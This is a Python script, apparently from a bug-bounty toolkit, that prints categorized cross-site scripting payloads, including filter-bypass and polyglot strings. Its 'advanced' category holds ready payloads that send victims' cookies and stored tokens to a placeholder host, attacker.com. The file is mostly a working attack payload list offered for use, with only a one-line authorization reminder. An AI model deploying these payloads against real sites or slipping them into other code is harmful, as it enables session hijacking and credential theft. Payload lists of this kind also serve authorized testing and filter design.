#!/usr/bin/env python3

# ╔═════════════════════════════════════════════════════════════════════╗
# ║ 🎯 XSS Payloader - Cross-Site Scripting Payload Generator          ║
# ║                                                                    ║
# ║ 🔧 Part of ReconForge Bug Bounty Toolkit                          ║
# ║ 🛡️  Generates various XSS payloads for security testing            ║
# ║                                                                    ║
# ║ 👨‍💻 Made by: N14N0_H4ck3r                                          ║
# ║ 🙏 Credits: github.com/Nianohacker07/ReconForge                     ║
# ╚═════════════════════════════════════════════════════════════════════╝

import argparse
import sys
import json
from urllib.parse import quote

class XSSPayloader:
    def __init__(self):
        self.payloads = {
            "basic": [
                "<script>alert(1)</script>",
                "<script>alert('XSS')</script>",
                "<script>alert(document.domain)</script>",
                "<script>alert(document.cookie)</script>",
            ],
            "encoded": [
                "&#60;script&#62;alert(1)&#60;/script&#62;",
                "%3Cscript%3Ealert(1)%3C/script%3E",
                "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
            ],
            "filter_bypass": [
                "<ScRiPt>alert(1)</ScRiPt>",
                "<script>alert(String.fromCharCode(88,83,83))</script>",
                "<svg onload=alert(1)>",
                "<img src=x onerror=alert(1)>",
                "<body onload=alert(1)>",
                "<iframe src=javascript:alert(1)>",
                "javascript:alert(1)",
                "<script>eval(atob('YWxlcnQoMSk='))</script>",  # alert(1) base64
            ],
            "advanced": [
                "<script>fetch('http://attacker.com/steal?cookie='+document.cookie)</script>",
                "<script>new Image().src='http://attacker.com/steal?cookie='+document.cookie</script>",
                "<script>window.location='http://attacker.com/steal?cookie='+document.cookie</script>",
                "<script>document.location='http://attacker.com/steal?token='+localStorage.getItem('token')</script>",
            ],
            "polyglot": [
                "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>"
            ]
        }

    def generate_payloads(self, category="all", encode_url=False, output_format="text"):
        """Generate XSS payloads based on category"""
        if category == "all":
            selected_payloads = []
            for cat_payloads in self.payloads.values():
                selected_payloads.extend(cat_payloads)
        elif category in self.payloads:
            selected_payloads = self.payloads[category]
        else:
            print(f"Error: Category '{category}' not found. Available categories: {list(self.payloads.keys())}")
            return []

        if encode_url:
            selected_payloads = [quote(payload) for payload in selected_payloads]

        return selected_payloads

    def print_payloads(self, payloads, output_format="text"):
        """Print payloads in specified format"""
        if output_format == "json":
            print(json.dumps(payloads, indent=2))
        elif output_format == "list":
            for i, payload in enumerate(payloads, 1):
                print(f"{i}. {payload}")
        else:  # text format
            for payload in payloads:
                print(payload)

    def list_categories(self):
        """List available payload categories"""
        print("Available XSS Payload Categories:")
        print("=" * 40)
        for category, payloads in self.payloads.items():
            print(f"🎯 {category.upper()}: {len(payloads)} payloads")
            print(f"   Example: {payloads[0]}")
            print()

def main():
    parser = argparse.ArgumentParser(
        description="XSS Payloader - Generate Cross-Site Scripting payloads for security testing",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 xss-payloader.py                    # Generate all payloads
  python3 xss-payloader.py -c basic           # Generate basic payloads
  python3 xss-payloader.py -c filter_bypass   # Generate filter bypass payloads
  python3 xss-payloader.py -u                 # URL encode payloads
  python3 xss-payloader.py -f json            # Output in JSON format
  python3 xss-payloader.py --list             # List all categories

Categories: basic, encoded, filter_bypass, advanced, polyglot
        """
    )
    
    parser.add_argument("-c", "--category", 
                        choices=["all", "basic", "encoded", "filter_bypass", "advanced", "polyglot"],
                        default="all",
                        help="Payload category to generate (default: all)")
    
    parser.add_argument("-u", "--url-encode", 
                        action="store_true",
                        help="URL encode the payloads")
    
    parser.add_argument("-f", "--format",
                        choices=["text", "json", "list"],
                        default="text",
                        help="Output format (default: text)")
    
    parser.add_argument("--list",
                        action="store_true",
                        help="List available payload categories")

    args = parser.parse_args()

    payloader = XSSPayloader()

    if args.list:
        payloader.list_categories()
        return

    payloads = payloader.generate_payloads(
        category=args.category,
        encode_url=args.url_encode,
        output_format=args.format
    )

    if payloads:
        if args.format != "json":
            print(f"🎯 XSS Payloads - Category: {args.category.upper()}")
            print("=" * 50)
        
        payloader.print_payloads(payloads, args.format)
        
        if args.format != "json":
            print(f"\n📊 Total payloads generated: {len(payloads)}")
            print("⚠️  Use these payloads responsibly for authorized testing only!")

if __name__ == "__main__":
    main()